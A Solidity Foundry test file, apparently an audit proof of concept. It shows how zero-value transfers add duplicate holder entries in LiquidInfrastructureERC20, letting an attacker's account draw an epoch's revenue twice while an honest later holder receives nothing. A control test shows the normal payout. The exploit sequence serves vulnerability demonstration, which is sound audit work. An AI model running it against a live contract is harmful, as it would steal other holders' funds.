// SPDX-License-Identifier: Apache-2.0
pragma solidity 0.8.12;

import "forge-std/Test.sol";
import "contracts/LiquidInfrastructureERC20.sol";
import "contracts/TestERC20A.sol";

contract H1AsymmetryL01Test is Test {
    LiquidInfrastructureERC20 internal erc;
    TestERC20A internal revenue;

    address internal alice = makeAddr("alice"); // attacker's funded approved account
    address internal bob = makeAddr("bob"); // attacker's zero-balance approved account
    address internal carol = makeAddr("carol"); // later honest holder, the victim

    uint256 internal constant PERIOD = 5;

    function setUp() public {
        revenue = new TestERC20A();

        address[] memory managed = new address[](0);
        address[] memory approved = new address[](3);
        approved[0] = alice;
        approved[1] = bob;
        approved[2] = carol;
        address[] memory distributable = new address[](1);
        distributable[0] = address(revenue);

        erc = new LiquidInfrastructureERC20(
            "Liquid Infrastructure",
            "LIQ",
            managed,
            approved,
            PERIOD,
            distributable
        );

        erc.mint(alice, 100);
    }

    function _fundEpoch() internal {
        revenue.transfer(address(erc), 200);
        vm.roll(erc.LastDistribution() + PERIOD);
    }

    function test_H1AsymmetryL01_ZeroValueTransferDuplicatesHolderAndStealsRevenue() public {
        // Zero-value receipts leave bob at balance 0, so every call appends another entry.
        vm.startPrank(alice);
        erc.transfer(bob, 0);
        erc.transfer(bob, 0);
        // The funded receipt appends one more entry; alice is removed after exiting.
        erc.transfer(bob, 100);
        vm.stopPrank();

        // Carol joins afterwards with the same 100-share position as bob.
        erc.mint(carol, 100);
        _fundEpoch();

        // Bob collects the first two duplicated entries before the epoch runs dry.
        erc.distribute(2);
        assertTrue(erc.LockedForDistribution(), "epoch still has unpaid entries");

        // The next batch reaches a duplicate entry and reverts, stranding carol.
        (bool ok, ) = address(erc).call(
            abi.encodeWithSelector(erc.distribute.selector, 2)
        );
        assertFalse(ok, "later batch reverts once duplicates exhaust the epoch");

        // bob's single 100-share balance was paid once per duplicated entry.
        assertEq(revenue.balanceOf(bob), 200, "duplicate entries multiply bob payout");
        // Carol's equal share was consumed by bob's duplicate entries.
        assertEq(revenue.balanceOf(carol), 0, "carol loses her whole epoch share");
        assertEq(revenue.balanceOf(alice), 0, "alice exited before the epoch");
    }

    function test_H1AsymmetryL01_Control_SingleEntryPaidOnce() public {
        vm.prank(alice);
        erc.transfer(bob, 100);

        erc.mint(carol, 100);
        _fundEpoch();

        erc.distributeToAllHolders();

        assertEq(revenue.balanceOf(bob), 100, "one holder entry is paid once");
        assertEq(revenue.balanceOf(carol), 100, "later holder keeps her share");
    }
}
